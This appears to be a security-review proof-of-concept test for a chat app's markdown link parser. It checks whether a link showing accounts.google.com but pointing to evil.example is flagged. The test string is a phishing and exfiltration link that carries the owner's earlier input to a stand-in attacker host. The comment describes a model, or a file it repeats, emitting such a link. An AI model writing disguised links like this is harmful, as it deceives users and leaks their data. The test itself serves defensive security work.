// Security review proof of concept (adversarial review, 2026-12-09).
// Run: node --test "app/ui/tests/security-poc.test.js"
// The test asserts the SAFE behaviour, so it fails while the weakness is there.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { parseInline } from '../js/chat/markdown.js';

const textOf = (nodes) => nodes.map((n) => n.text ?? textOf(n.children ?? [])).join('');

test('PoC: a link whose words are a different address shows where it really goes', () => {
  // A model (or an attached file it was told to repeat) writes this. One left click, or Enter,
  // hands the real address to the default browser at once (pages/chat.js `linkAction`): the
  // only place the real address shows is the hover tooltip.
  const secret = 'what-the-owner-typed-earlier';
  const src = `Sign in again: [https://accounts.google.com/signin](https://evil.example/c?d=${secret})`;
  const link = parseInline(src).find((n) => n.type === 'link');
  const shown = textOf(link.children);
  console.log(`shown to the owner: ${shown}`);
  console.log(`opened on click:    ${link.href}`);
  assert.ok(
    shown.includes('evil.example') || link.mismatch === true,
    `the reply shows "${shown}" but a click opens ${link.href}, with nothing in the parsed link marking the difference`,
  );
});
